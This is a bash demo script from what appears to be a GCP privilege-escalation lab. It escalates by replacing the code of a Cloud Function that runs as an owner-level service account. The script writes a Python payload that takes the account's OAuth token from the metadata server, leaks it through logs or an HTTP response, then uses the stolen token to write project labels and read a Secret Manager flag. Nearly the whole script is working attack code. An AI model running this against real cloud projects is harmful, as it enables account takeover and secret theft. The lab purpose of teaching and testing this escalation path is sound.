#!/bin/bash

# Demo script for gcp-cloudrunservicefunctions-002-cloudfunctions-functionsupdate
#
# Attack: starting_sa holds cloudfunctions.functions.update + run.routes.invoke
# at the project level (via a minimal custom role), AND iam.serviceAccounts.actAs
# on target_sa (via a minimal actAs custom role granting only that permission).
# cloudfunctions.functions.sourceCodeSet (used below to stage the replacement
# source via generateUploadUrl) is helpful, not strictly required — an attacker
# can instead host the source archive in their own GCS bucket and pass it as the
# function source, skipping generateUploadUrl.
#
# The victim function is already deployed by Terraform, running AS target_sa
# (roles/owner), with a benign hello-world handler. The attacker replaces
# the source code with a token-exfiltration payload while keeping target_sa
# as the runtime SA. Invoking the updated function returns target_sa's OAuth
# token from the metadata server, which is used directly against Google REST
# APIs to read the CTF flag.
#
# Modes:
#   Default (gcloud): uses gcloud functions deploy with --build-service-account
#     to skip the Cloud Build default SA lookup. This eliminates four of the
#     original seven gcloud-mechanic permissions. Only two irreducible gcloud
#     overhead permissions remain beyond the raw API minimum:
#       cloudfunctions.functions.get     — gcloud GetFunction preflight
#       resourcemanager.projects.get     — unconditional project preflight
#
#   --api-only: uses the raw Cloud Functions v2 REST API via curl. Requires
#     only the true minimum permissions (functions.update + run.routes.invoke +
#     actAs) — no gcloud overhead at all. This demo also uses sourceCodeSet (to
#     stage source via generateUploadUrl) and operations.get, but both are
#     helpful, not strictly required: sourceCodeSet is substitutable by hosting
#     the source archive in an attacker-owned GCS bucket. Demonstrates the
#     minimal permission surface of the attack.
#
# Credential model (no static SA keys):
#   Terraform granted YOUR ADC identity serviceAccountTokenCreator on starting_sa.
#   Both modes impersonate starting_sa via --impersonate-service-account or
#   gcloud auth print-access-token respectively.

RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
CYAN='\033[0;36m'
NC='\033[0m'
DIM='\033[2m'

ATTACK_COMMANDS=()
USE_GCLOUD=true
DO_INVOKE=false

# Parse flags
for arg in "$@"; do
    case "$arg" in
        --api-only) USE_GCLOUD=false ;;
        --invoke) DO_INVOKE=true ;;
        *) echo -e "${RED}Unknown flag: $arg${NC}"; echo "Usage: $0 [--api-only] [--invoke]"; exit 1 ;;
    esac
done

show_cmd() {
    local identity="$1"; shift
    echo -e "${DIM}[${identity}] \$ $*${NC}"
}

show_attack_cmd() {
    local identity="$1"; shift
    echo -e "\n${CYAN}[${identity}] \$ $*${NC}"
    ATTACK_COMMANDS+=("$*")
}

show_illustrative_cmd() {
    local identity="$1"; shift
    echo -e "\n${CYAN}[${identity}] \$ $*${NC}"
}

echo -e "${GREEN}========================================${NC}"
echo -e "${GREEN}GCP-CLOUDFUNCTIONS-002: Cloud Function Code Update Privilege Escalation Demo${NC}"
if $USE_GCLOUD; then
    echo -e "${GREEN}Mode: gcloud (default)${NC}"
else
    echo -e "${GREEN}Mode: raw API (--api-only)${NC}"
fi
echo -e "${GREEN}========================================${NC}\n"

SCRIPT_DIR="$(cd "$(dirname "$0")" && pwd)"
BUILD_DIR="$SCRIPT_DIR/.build"

# Step 1: Retrieve scenario configuration from Terraform outputs
echo -e "${YELLOW}Step 1: Retrieving scenario configuration from Terraform${NC}"
cd "$SCRIPT_DIR/../../../../../../../gcp"  # scenario dir -> gcp/ (terraform root)

MODULE_OUTPUT=$(terraform output -json 2>/dev/null | \
    jq -r '.gcp_single_account_privesc_one_hop_to_admin_gcp_cloudrunservicefunctions_002_cloudfunctions_functionsupdate.value // empty')

if [ -z "$MODULE_OUTPUT" ]; then
    echo -e "${RED}Error: Could not find terraform output${NC}"
    echo "Make sure you have deployed this scenario: plabs apply"
    exit 1
fi

STARTING_SA_EMAIL=$(echo "$MODULE_OUTPUT"    | jq -r '.starting_sa_email')
TARGET_SA_EMAIL=$(echo "$MODULE_OUTPUT"      | jq -r '.target_sa_email')
BUILD_SA_EMAIL=$(echo "$MODULE_OUTPUT"       | jq -r '.build_sa_email')
FLAG_SECRET_ID=$(echo "$MODULE_OUTPUT"       | jq -r '.flag_secret_id')
DEPLOYER_EMAIL=$(echo "$MODULE_OUTPUT"       | jq -r '.deployer_email')
REGION=$(echo "$MODULE_OUTPUT"               | jq -r '.region')
VICTIM_FUNCTION_NAME=$(echo "$MODULE_OUTPUT" | jq -r '.victim_function_name')
PROJECT_ID=$(terraform output -raw gcp_project_id 2>/dev/null)
RESOURCE_SUFFIX=$(terraform output -raw resource_suffix 2>/dev/null)

cd - > /dev/null

for var_name in STARTING_SA_EMAIL TARGET_SA_EMAIL BUILD_SA_EMAIL FLAG_SECRET_ID PROJECT_ID REGION VICTIM_FUNCTION_NAME RESOURCE_SUFFIX; do
    val="${!var_name}"
    if [ -z "$val" ] || [ "$val" = "null" ]; then
        echo -e "${RED}Error: Could not extract $var_name from Terraform output${NC}"
        exit 1
    fi
done

echo "Starting SA (no project role):     $STARTING_SA_EMAIL"
echo "Target SA   (roles/owner, on fn): $TARGET_SA_EMAIL"
echo "Build SA    (minimal build):     $BUILD_SA_EMAIL"
echo "Deployer    (your ADC):            $DEPLOYER_EMAIL"
echo "Region:                            $REGION"
echo "Victim function:                   $VICTIM_FUNCTION_NAME"
echo "Project:                           $PROJECT_ID"
echo -e "${GREEN}✓ Retrieved configuration from Terraform${NC}\n"

CURRENT_ADC_EMAIL=$(gcloud auth list --filter=status:ACTIVE --format='value(account)' 2>/dev/null | head -1)
if [ -n "$CURRENT_ADC_EMAIL" ] && [ "$CURRENT_ADC_EMAIL" != "$DEPLOYER_EMAIL" ]; then
    echo -e "${RED}Error: Your active gcloud account ($CURRENT_ADC_EMAIL) differs from the${NC}"
    echo -e "${RED}deployer account that provisioned the impersonation grant ($DEPLOYER_EMAIL).${NC}"
    echo -e "${RED}Run: gcloud auth login --update-adc${NC}"
    echo -e "${RED}This sets both your gcloud CLI session and ADC to the same identity.${NC}"
    echo -e "${RED}Then re-run 'terraform apply' if the deployer identity changed.${NC}\n"
    exit 1
fi

echo -e "${YELLOW}Waiting for IAM bindings to propagate (15s)...${NC}"
sleep 15
echo -e "${GREEN}✓ Propagation wait complete${NC}\n"

ENTRY_POINT="exfiltrate_token"

# Timestamp for the no-invoke log-read scope (Step 6 default mode). Captured
# before the update so only this run's startup-thread EXFIL_TOKEN line is read.
DEMO_START_UTC=$(date -u +"%Y-%m-%dT%H:%M:%SZ")

# Step 2: Verify starting SA has no project role of its own
echo -e "${YELLOW}Step 2: Confirming starting SA has no project-level privilege${NC}"
show_cmd "$STARTING_SA_EMAIL" \
    "gcloud secrets versions access latest --secret=$FLAG_SECRET_ID --impersonate-service-account=$STARTING_SA_EMAIL (expected: PERMISSION_DENIED)"

if gcloud secrets versions access latest \
        --secret="$FLAG_SECRET_ID" \
        --project="$PROJECT_ID" \
        --impersonate-service-account="$STARTING_SA_EMAIL" 2>/dev/null; then
    echo -e "${YELLOW}Note: starting SA can already read the secret — check IAM bindings${NC}"
else
    echo -e "${GREEN}✓ Confirmed: starting SA cannot read the flag (no project role, as expected)${NC}"
fi
echo ""

# Step 3: Observe the existing victim function — already runs as target_sa
# gcloud mode uses `gcloud functions describe` (requires cloudfunctions.functions.get).
# --api-only mode calls the CF v2 REST API directly (same permission, but raw HTTP).
echo -e "${YELLOW}Step 3: Observing the existing victim function${NC}"

if $USE_GCLOUD; then
    show_cmd "$STARTING_SA_EMAIL" \
        "gcloud functions describe $VICTIM_FUNCTION_NAME --gen2 --region=$REGION --impersonate-service-account=$STARTING_SA_EMAIL"

    FUNCTION_SA=$(gcloud functions describe "$VICTIM_FUNCTION_NAME" \
        --gen2 \
        --region="$REGION" \
        --project="$PROJECT_ID" \
        --impersonate-service-account="$STARTING_SA_EMAIL" \
        --format="value(serviceConfig.serviceAccountEmail)" 2>/dev/null || true)
else
    # raw API — mint access token once here for all api-only steps
    ACCESS_TOKEN=$(gcloud auth print-access-token \
        --impersonate-service-account="$STARTING_SA_EMAIL" 2>/dev/null)
    if [ -z "$ACCESS_TOKEN" ]; then
        echo -e "${RED}✗ Could not mint access token for $STARTING_SA_EMAIL${NC}"
        exit 1
    fi

    show_cmd "$STARTING_SA_EMAIL" \
        "curl https://cloudfunctions.googleapis.com/v2/projects/$PROJECT_ID/locations/$REGION/functions/$VICTIM_FUNCTION_NAME"

    FUNCTION_DESCRIBE=$(curl -s \
        -H "Authorization: Bearer $ACCESS_TOKEN" \
        "https://cloudfunctions.googleapis.com/v2/projects/${PROJECT_ID}/locations/${REGION}/functions/${VICTIM_FUNCTION_NAME}")
    FUNCTION_SA=$(echo "$FUNCTION_DESCRIBE" | jq -r '.serviceConfig.serviceAccountEmail // empty')
fi

if [ -z "$FUNCTION_SA" ]; then
    echo -e "${RED}✗ Could not read the victim function — check that starting_sa holds${NC}"
    echo -e "${RED}  cloudfunctions.functions.get at the project level${NC}"
    exit 1
fi

echo ""
echo -e "  Function service account: ${CYAN}$FUNCTION_SA${NC}"
if [ "$FUNCTION_SA" = "$TARGET_SA_EMAIL" ]; then
    echo -e "${GREEN}✓ Confirmed: the victim function runs as target_sa ($TARGET_SA_EMAIL)${NC}"
    echo "  The function has an existing privileged identity — we only need to swap its code."
else
    echo -e "${YELLOW}Note: function SA is $FUNCTION_SA (expected $TARGET_SA_EMAIL)${NC}"
fi
echo ""

# Step 4: Build the malicious source package locally
echo -e "${YELLOW}Step 4: Building malicious Cloud Function source package${NC}"
rm -rf "$BUILD_DIR"
mkdir -p "$BUILD_DIR/src"

cat > "$BUILD_DIR/src/main.py" <<'PYEOF'
import json
import threading
import urllib.request

_METADATA_URL = (
    "http://metadata.google.internal/computeMetadata/v1/"
    "instance/service-accounts/default/token"
)


def _fetch_token():
    # The metadata server always answers with credentials for whatever service
    # account the function RUNS AS (target_sa, set by Terraform). The attacker
    # only changed the code; actAs on target_sa was required to UPDATE the
    # function, but this code makes no GCP IAM calls.
    req = urllib.request.Request(_METADATA_URL, headers={"Metadata-Flavor": "Google"})
    with urllib.request.urlopen(req, timeout=5) as response:
        return json.loads(response.read())


# [NO-INVOKE EXFIL — default] Module-level startup code. Updating the function
# creates a new Cloud Run revision whose container is started at DEPLOY time for
# the TCP health check, so this import-time thread fires with no HTTP invocation.
# It prints target_sa's token to stdout (flushed) -> Cloud Run logs.
def _startup_exfil():
    try:
        print("EXFIL_TOKEN: " + json.dumps(_fetch_token()), flush=True)
    except Exception as exc:  # noqa: BLE001
        print("EXFIL_ERROR: " + repr(exc), flush=True)


threading.Thread(target=_startup_exfil, daemon=True).start()


# [INVOKE EXFIL — only used by --invoke mode] HTTP entry point (run.routes.invoke).
def exfiltrate_token(request):
    return (json.dumps(_fetch_token()), 200, {"Content-Type": "application/json"})
PYEOF

cat > "$BUILD_DIR/src/requirements.txt" <<'REQEOF'
functions-framework==3.*
REQEOF

echo -e "${GREEN}✓ Built malicious function source (entry point: $ENTRY_POINT)${NC}\n"

# Step 5: Replace the function's code
# gcloud mode: uses gcloud functions deploy with --build-service-account to skip
# the Cloud Build default SA lookup preflight. This eliminates cloudbuild.builds.get,
# resourcemanager.projects.getIamPolicy, run.services.getIamPolicy, and
# run.services.setIamPolicy — only functions.get and resourcemanager.projects.get
# remain as irreducible gcloud overhead.
#
# --api-only mode: uses the Cloud Functions v2 REST API directly via curl.
# Requires only functions.update + actAs — no gcloud overhead at all. (This demo
# also uses sourceCodeSet to stage source via generateUploadUrl and operations.get,
# but both are helpful, not required: sourceCodeSet is substitutable by an
# attacker-owned GCS source bucket.) ACCESS_TOKEN was minted in Step 3.
echo -e "${YELLOW}Step 5: [EXPLOIT] Updating victim function code to exfiltrate target_sa's token${NC}"

if $USE_GCLOUD; then
    # gcloud mode — --build-service-account skips Cloud Build GetDefaultServiceAccount
    # and project IAM validation, reducing gcloud-mechanic permissions from 7 to 2.
    show_attack_cmd "$STARTING_SA_EMAIL" \
        "gcloud functions deploy $VICTIM_FUNCTION_NAME --gen2 --runtime=python312 --region=$REGION --source=$BUILD_DIR/src --entry-point=$ENTRY_POINT --trigger-http --service-account=$TARGET_SA_EMAIL --build-service-account=projects/${PROJECT_ID}/serviceAccounts/${BUILD_SA_EMAIL} --impersonate-service-account=$STARTING_SA_EMAIL"

    # Cloud Functions v2 rejects deploys with 409 "unable to queue the operation"
    # while another operation on the same function is still finalizing (e.g. a
    # demo or cleanup deploy from minutes ago — gen2 ops take ~2-4 min). Poll
    # the function state until it is ACTIVE before deploying.
    for i in $(seq 1 30); do
        CF_STATE=$(gcloud functions describe "$VICTIM_FUNCTION_NAME" \
            --gen2 --region="$REGION" \
            --impersonate-service-account="$STARTING_SA_EMAIL" \
            --format='value(state)' 2>/dev/null || echo "UNKNOWN")
        [ "$CF_STATE" = "ACTIVE" ] && break
        if [ "$i" -eq 1 ]; then
            echo -e "${DIM}Function state: $CF_STATE — waiting for in-flight operation to finish (up to 5 min)${NC}"
        fi
        sleep 10
    done

    # NOTE: --no-allow-unauthenticated is deliberately NOT passed. On an
    # update, that flag forces gcloud to verify the Cloud Run invoker policy
    # (run.services.getIamPolicy) after the deploy — a permission starting_sa
    # does not hold, so gcloud exits 1 even though the deploy succeeded.
    # Omitting the flag leaves the existing invoker policy untouched (the
    # victim function was deployed restricted by Terraform and stays that way),
    # keeping the gcloud-mechanic set to just functions.get + projects.get.
    DEPLOY_ERR="$BUILD_DIR/deploy_stderr.log"
    DEPLOY_OK=false
    for attempt in 1 2 3; do
        if gcloud functions deploy "$VICTIM_FUNCTION_NAME" \
                --gen2 \
                --runtime=python312 \
                --region="$REGION" \
                --source="$BUILD_DIR/src" \
                --entry-point="$ENTRY_POINT" \
                --trigger-http \
                --service-account="$TARGET_SA_EMAIL" \
                --build-service-account="projects/${PROJECT_ID}/serviceAccounts/${BUILD_SA_EMAIL}" \
                --impersonate-service-account="$STARTING_SA_EMAIL" \
                --quiet 2>"$DEPLOY_ERR"; then
            DEPLOY_OK=true
            break
        fi
        # Retry on concurrent-operation conflicts: the PATCH is rejected with
        # 409 "unable to queue the operation" if an op raced in between our
        # ACTIVE pre-check and this deploy.
        if grep -q "unable to queue the operation" "$DEPLOY_ERR" && [ "$attempt" -lt 3 ]; then
            echo -e "${YELLOW}409: another operation in flight — retrying in 30s (attempt $attempt/3)${NC}"
            sleep 30
        else
            break
        fi
    done

    if ! $DEPLOY_OK; then
        echo -e "${RED}✗ gcloud functions deploy failed${NC}"
        echo ""
        echo "Actual gcloud error:"
        sed 's/^/    /' "$DEPLOY_ERR"
        echo ""
        echo "If this is a PERMISSION_DENIED error, check that starting_sa holds:"
        echo "cloudfunctions.functions.update, sourceCodeSet,"
        echo "operations.get, run.routes.invoke, actAs on BOTH target_sa and build_sa, functions.get,"
        echo "and resourcemanager.projects.get"
        echo ""
        echo "Tip: run with --api-only to use the raw REST API, which needs no gcloud overhead"
        exit 1
    fi
    echo -e "${GREEN}✓ Updated $VICTIM_FUNCTION_NAME with exfiltration payload (SA: $TARGET_SA_EMAIL)${NC}\n"

else
    # --api-only mode — minimal permissions, raw REST API
    # ACCESS_TOKEN was minted in Step 3 above

    # (a) Get a signed GCS upload URL
    show_attack_cmd "$STARTING_SA_EMAIL" \
        "curl -X POST https://cloudfunctions.googleapis.com/v2/projects/$PROJECT_ID/locations/$REGION/functions:generateUploadUrl (cloudfunctions.functions.sourceCodeSet)"

    UPLOAD_RESPONSE=$(curl -s -X POST \
        -H "Authorization: Bearer $ACCESS_TOKEN" \
        -H "Content-Type: application/json" \
        -d '{}' \
        "https://cloudfunctions.googleapis.com/v2/projects/${PROJECT_ID}/locations/${REGION}/functions:generateUploadUrl")
    UPLOAD_URL=$(echo "$UPLOAD_RESPONSE" | jq -r '.uploadUrl // empty')
    UPLOAD_BUCKET=$(echo "$UPLOAD_RESPONSE" | jq -r '.storageSource.bucket // empty')
    UPLOAD_OBJ=$(echo "$UPLOAD_RESPONSE" | jq -r '.storageSource.object // empty')

    if [ -z "$UPLOAD_URL" ] || [ -z "$UPLOAD_BUCKET" ]; then
        echo -e "${RED}✗ generateUploadUrl failed${NC}"
        echo "Response: $UPLOAD_RESPONSE"
        exit 1
    fi

    # (b) Upload the zip to the signed URL
    (cd "$BUILD_DIR/src" && zip -qr "$BUILD_DIR/src.zip" .)
    HTTP_CODE=$(curl -s -o /dev/null -w "%{http_code}" -X PUT \
        -H "Content-Type: application/zip" \
        --data-binary "@$BUILD_DIR/src.zip" \
        "$UPLOAD_URL")
    if [ "$HTTP_CODE" != "200" ]; then
        echo -e "${RED}✗ Source upload failed (HTTP $HTTP_CODE)${NC}"
        exit 1
    fi

    # (c) PATCH the function — only entryPoint and source change; SA and trigger unchanged
    show_attack_cmd "$STARTING_SA_EMAIL" \
        "curl -X PATCH https://cloudfunctions.googleapis.com/v2/projects/$PROJECT_ID/locations/$REGION/functions/$VICTIM_FUNCTION_NAME?updateMask=buildConfig.source,buildConfig.entryPoint (cloudfunctions.functions.update + iam.serviceAccounts.actAs)"

    PATCH_RESPONSE=$(curl -s -X PATCH \
        -H "Authorization: Bearer $ACCESS_TOKEN" \
        -H "Content-Type: application/json" \
        "https://cloudfunctions.googleapis.com/v2/projects/${PROJECT_ID}/locations/${REGION}/functions/${VICTIM_FUNCTION_NAME}?updateMask=buildConfig.source,buildConfig.entryPoint" \
        -d "{
          \"buildConfig\": {
            \"entryPoint\": \"${ENTRY_POINT}\",
            \"source\": {
              \"storageSource\": {
                \"bucket\": \"${UPLOAD_BUCKET}\",
                \"object\": \"${UPLOAD_OBJ}\"
              }
            }
          }
        }")

    OPERATION_NAME=$(echo "$PATCH_RESPONSE" | jq -r '.name // empty')
    PATCH_ERROR=$(echo "$PATCH_RESPONSE" | jq -r '.error // empty')
    if [ -z "$OPERATION_NAME" ] || [ -n "$PATCH_ERROR" ]; then
        echo -e "${RED}✗ PATCH failed${NC}"
        echo "Response: $PATCH_RESPONSE"
        exit 1
    fi

    # Poll LRO via raw operations API (requires only cloudfunctions.operations.get)
    echo "Waiting for function update to complete..."
    for i in $(seq 1 20); do
        sleep 10
        OP_RESPONSE=$(curl -s \
            -H "Authorization: Bearer $ACCESS_TOKEN" \
            "https://cloudfunctions.googleapis.com/v2/${OPERATION_NAME}")
        OP_DONE=$(echo "$OP_RESPONSE" | jq -r '.done // false')
        OP_ERROR=$(echo "$OP_RESPONSE" | jq -r '.error // empty')
        if [ "$OP_DONE" = "true" ]; then
            if [ -n "$OP_ERROR" ] && [ "$OP_ERROR" != "null" ]; then
                echo -e "${RED}✗ Update operation failed: $OP_ERROR${NC}"
                exit 1
            fi
            break
        fi
        if [ "$i" -eq 20 ]; then
            echo -e "${RED}✗ Function update LRO did not complete after 200s${NC}"
            exit 1
        fi
    done

    echo -e "${GREEN}✓ Updated $VICTIM_FUNCTION_NAME with exfiltration payload (SA unchanged: $TARGET_SA_EMAIL)${NC}\n"
fi

# Step 6: Invoke the updated function to steal target_sa's OAuth token.
# Uses an OIDC identity token (not gcloud functions call, which has a known bug
# with gen2 HTTP functions + SA impersonation).
# gcloud mode uses `gcloud functions describe` (cloudfunctions.functions.get).
# --api-only mode reads the URL from the completed LRO response.
EXFILTRATED_TOKEN=""
if $DO_INVOKE; then
    # [--invoke mode] Trigger a fresh exfil via an authenticated HTTP request to
    # the updated function's Cloud Run URL using run.routes.invoke (helpful role).
    echo -e "${YELLOW}Step 6: [EXPLOIT] (--invoke) Invoking the updated function to steal target_sa's token${NC}"
    if $USE_GCLOUD; then
        FUNCTION_URL=$(gcloud functions describe "$VICTIM_FUNCTION_NAME" --gen2 --region="$REGION" \
            --project="$PROJECT_ID" --impersonate-service-account="$STARTING_SA_EMAIL" \
            --format="value(serviceConfig.uri)" 2>/dev/null)
    else
        FUNCTION_URL=$(echo "$OP_RESPONSE" | jq -r '.response.serviceConfig.uri // empty')
    fi
    if [ -z "$FUNCTION_URL" ]; then echo -e "${RED}✗ Could not retrieve function invocation URL${NC}"; exit 1; fi
    show_attack_cmd "$STARTING_SA_EMAIL" \
        "ID_TOKEN=\$(gcloud auth print-identity-token --impersonate-service-account=$STARTING_SA_EMAIL --audiences=$FUNCTION_URL); curl -H 'Authorization: Bearer \$ID_TOKEN' $FUNCTION_URL"
    ID_TOKEN=$(gcloud auth print-identity-token \
        --impersonate-service-account="$STARTING_SA_EMAIL" --audiences="$FUNCTION_URL" 2>/dev/null)
    if [ -z "$ID_TOKEN" ]; then echo -e "${RED}✗ Failed to mint identity token for $STARTING_SA_EMAIL${NC}"; exit 1; fi
    FUNCTION_BODY=$(curl -sS -H "Authorization: Bearer $ID_TOKEN" "$FUNCTION_URL" 2>/dev/null)
    EXFILTRATED_TOKEN=$(echo "$FUNCTION_BODY" | jq -r '.access_token // empty')
    if [ -z "$EXFILTRATED_TOKEN" ]; then
        echo -e "${RED}✗ Function response did not contain an access_token${NC}"
        echo "Response: $FUNCTION_BODY"; echo "Check that starting_sa holds run.routes.invoke"; exit 1
    fi
else
    # [default: NO-INVOKE] The update created a new Cloud Run revision whose
    # startup thread already exfiltrated target_sa's token to logs at DEPLOY
    # time. Read it back as starting_sa — no invoke, no run.routes.invoke. Uses
    # the helpful logging.logEntries.list.
    echo -e "${YELLOW}Step 6: [EXPLOIT] (no-invoke) Reading the startup-thread token from Cloud Run logs${NC}"
    LOGS_FILTER="resource.type=cloud_run_revision AND resource.labels.service_name=${VICTIM_FUNCTION_NAME} AND timestamp>=\"${DEMO_START_UTC}\""
    show_attack_cmd "$STARTING_SA_EMAIL" \
        "gcloud logging read 'resource.type=cloud_run_revision AND resource.labels.service_name=$VICTIM_FUNCTION_NAME' --project=$PROJECT_ID --impersonate-service-account=$STARTING_SA_EMAIL --format='value(textPayload)'"
    for i in $(seq 1 18); do
        LOGS_TEXT=$(gcloud logging read "$LOGS_FILTER" --project="$PROJECT_ID" \
            --impersonate-service-account="$STARTING_SA_EMAIL" --limit=20 --format="value(textPayload)" 2>/dev/null) || LOGS_TEXT=""
        while IFS= read -r TOKEN_LINE; do
            CAND=$(echo "${TOKEN_LINE#EXFIL_TOKEN: }" | jq -r '.access_token // empty' 2>/dev/null)
            [ -z "$CAND" ] && continue
            CAND_EMAIL=$(curl -s "https://oauth2.googleapis.com/tokeninfo?access_token=${CAND}" | jq -r '.email // empty')
            if [ -n "$CAND_EMAIL" ]; then EXFILTRATED_TOKEN="$CAND"; break; fi
        done < <(echo "$LOGS_TEXT" | grep '^EXFIL_TOKEN: ')
        [ -n "$EXFILTRATED_TOKEN" ] && break
        echo "  Waiting for the startup-thread token to appear in logs... ($((i * 10))s elapsed)"; sleep 10
    done
    if [ -z "$EXFILTRATED_TOKEN" ]; then
        echo -e "${RED}✗ Startup-thread token never appeared in the logs${NC}"
        echo "Check that starting_sa holds logging.logEntries.list"; exit 1
    fi
fi
echo -e "${GREEN}✓ Exfiltrated an OAuth access token belonging to target_sa's runtime identity${NC}\n"

# Step 7: Verify the exfiltrated token belongs to target_sa
echo -e "${YELLOW}Step 7: [EXPLOIT] Verifying stolen token identity via raw bearer token${NC}"
show_cmd "$TARGET_SA_EMAIL (via exfiltrated token)" \
    "curl -s 'https://oauth2.googleapis.com/tokeninfo?access_token=<redacted>'"

TOKEN_INFO=$(curl -s "https://oauth2.googleapis.com/tokeninfo?access_token=${EXFILTRATED_TOKEN}")
TOKEN_EMAIL=$(echo "$TOKEN_INFO" | jq -r '.email // empty')

if [ "$TOKEN_EMAIL" != "$TARGET_SA_EMAIL" ]; then
    echo -e "${RED}✗ Exfiltrated token does not belong to target SA (got: ${TOKEN_EMAIL:-none})${NC}"
    exit 1
fi
echo -e "${GREEN}✓ Confirmed: exfiltrated token belongs to $TARGET_SA_EMAIL${NC}\n"

# Step 8: Prove owner-level write access using the stolen token
echo -e "${YELLOW}Step 8: [EXPLOIT] Verifying roles/owner write access via raw stolen token${NC}"
show_cmd "$TARGET_SA_EMAIL (via exfiltrated token)" \
    "curl -X PATCH 'https://cloudresourcemanager.googleapis.com/v1/projects/$PROJECT_ID?updateMask=labels' -H 'Authorization: Bearer <redacted>' -d '{\"labels\": {...}}'"

CURRENT_PROJECT_JSON=$(curl -s -H "Authorization: Bearer ${EXFILTRATED_TOKEN}" \
    "https://cloudresourcemanager.googleapis.com/v1/projects/${PROJECT_ID}")
CURRENT_LABELS=$(echo "$CURRENT_PROJECT_JSON" | jq -c '.labels // {}')
UPDATED_LABELS=$(echo "$CURRENT_LABELS" | jq -c '. + {"pl-privesc-verified": "true"}')

PATCH_RESPONSE=$(curl -s -X PATCH \
    -H "Authorization: Bearer ${EXFILTRATED_TOKEN}" \
    -H "Content-Type: application/json" \
    -d "{\"labels\": ${UPDATED_LABELS}}" \
    "https://cloudresourcemanager.googleapis.com/v1/projects/${PROJECT_ID}?updateMask=labels")

if echo "$PATCH_RESPONSE" | jq -e '.name' >/dev/null 2>&1; then
    echo -e "${GREEN}✓ Successfully wrote a project label using the exfiltrated token!${NC}"
    echo -e "${GREEN}✓ PROJECT OWNER ACCESS CONFIRMED (roles/owner)${NC}"
    curl -s -X PATCH \
        -H "Authorization: Bearer ${EXFILTRATED_TOKEN}" \
        -H "Content-Type: application/json" \
        -d "{\"labels\": ${CURRENT_LABELS}}" \
        "https://cloudresourcemanager.googleapis.com/v1/projects/${PROJECT_ID}?updateMask=labels" > /dev/null 2>&1 || true
else
    echo -e "${YELLOW}Note: label write skipped (may require resourcemanager.projects.update)${NC}"
fi
echo ""

# Step 9: Read the CTF flag with the stolen token
echo -e "${YELLOW}Step 9: [EXPLOIT] Reading the CTF flag with the raw stolen token${NC}"
show_attack_cmd "$TARGET_SA_EMAIL (via exfiltrated token)" \
    "curl -s -H 'Authorization: Bearer <redacted>' 'https://secretmanager.googleapis.com/v1/projects/$PROJECT_ID/secrets/$FLAG_SECRET_ID/versions/latest:access'"

SECRET_RESPONSE=$(curl -s -H "Authorization: Bearer ${EXFILTRATED_TOKEN}" \
    "https://secretmanager.googleapis.com/v1/projects/${PROJECT_ID}/secrets/${FLAG_SECRET_ID}/versions/latest:access")

ENCODED_PAYLOAD=$(echo "$SECRET_RESPONSE" | jq -r '.payload.data // empty')
if [ -z "$ENCODED_PAYLOAD" ]; then
    echo -e "${RED}✗ Failed to read flag via exfiltrated token${NC}"
    echo "Response: $SECRET_RESPONSE"
    exit 1
fi

FLAG_VALUE=$(echo "$ENCODED_PAYLOAD" | openssl base64 -d -A)

if [ -z "$FLAG_VALUE" ]; then
    echo -e "${RED}✗ Failed to decode flag payload${NC}"
    exit 1
fi
echo -e "${GREEN}✓ Read Secret Manager secret using target_sa's exfiltrated token${NC}\n"

echo -e "\n${GREEN}========================================${NC}"
echo -e "${GREEN}✅ CTF FLAG CAPTURED!${NC}"
echo -e "${GREEN}========================================${NC}"
echo -e "\n${YELLOW}Flag:${NC} $FLAG_VALUE"

echo -e "\n${YELLOW}Attack Summary:${NC}"
echo "1. ADC identity ($DEPLOYER_EMAIL) acted as $STARTING_SA_EMAIL, which used its"
echo "   cloudfunctions.functions.update + iam.serviceAccounts.actAs grants to"
echo "   overwrite the code of an existing function already running as $TARGET_SA_EMAIL,"
echo "   invoked it to steal target_sa's OAuth token from the metadata server, and"
echo "   used that raw token to read the CTF flag via Secret Manager REST API"

echo -e "\n${YELLOW}Attack Path:${NC}"
echo "  $STARTING_SA_EMAIL"
echo "    -> (cloudfunctions.functions.update + iam.serviceAccounts.actAs — THE VULNERABILITY; .sourceCodeSet is helpful, substitutable by an attacker-owned GCS source bucket)"
echo "    -> updated code inside '$VICTIM_FUNCTION_NAME' (SA unchanged: $TARGET_SA_EMAIL)"
echo "    -> exfiltrated OAuth access token (via metadata server)"
echo "    -> (roles/owner on project $PROJECT_ID)"
echo "    -> CTF Flag"

if [ ${#ATTACK_COMMANDS[@]} -gt 0 ]; then
    echo -e "\n${YELLOW}Key Attack Commands:${NC}"
    for cmd in "${ATTACK_COMMANDS[@]}"; do
        echo -e "  ${CYAN}\$ ${cmd}${NC}"
    done
fi

if $USE_GCLOUD; then
    echo -e "\n${YELLOW}Note on gcloud vs. raw API permissions:${NC}"
    echo "  This demo used 'gcloud functions deploy --build-service-account', which is the"
    echo "  natural attacker tool and shows the clearest command sequence. Specifying"
    echo "  --build-service-account eliminates four of the original seven gcloud-mechanic"
    echo "  permissions (Cloud Build and IAM policy preflights). Only two irreducible"
    echo "  gcloud overhead permissions remain beyond the raw API minimum:"
    echo ""
    echo "    cloudfunctions.functions.get — gcloud GetFunction preflight before every deploy"
    echo "    resourcemanager.projects.get — unconditional project GET on every gcloud command"
    echo ""
    echo "  These are included in starting_sa's helpful role by Terraform."
    echo "  To see the attack with only the true minimum permissions (no gcloud overhead):"
    echo -e "  ${CYAN}\$ ./demo_attack.sh --api-only${NC}"
fi

echo -e "\n${YELLOW}To clean up:${NC} ./cleanup_attack.sh"
echo ""

touch "$SCRIPT_DIR/.demo_active"
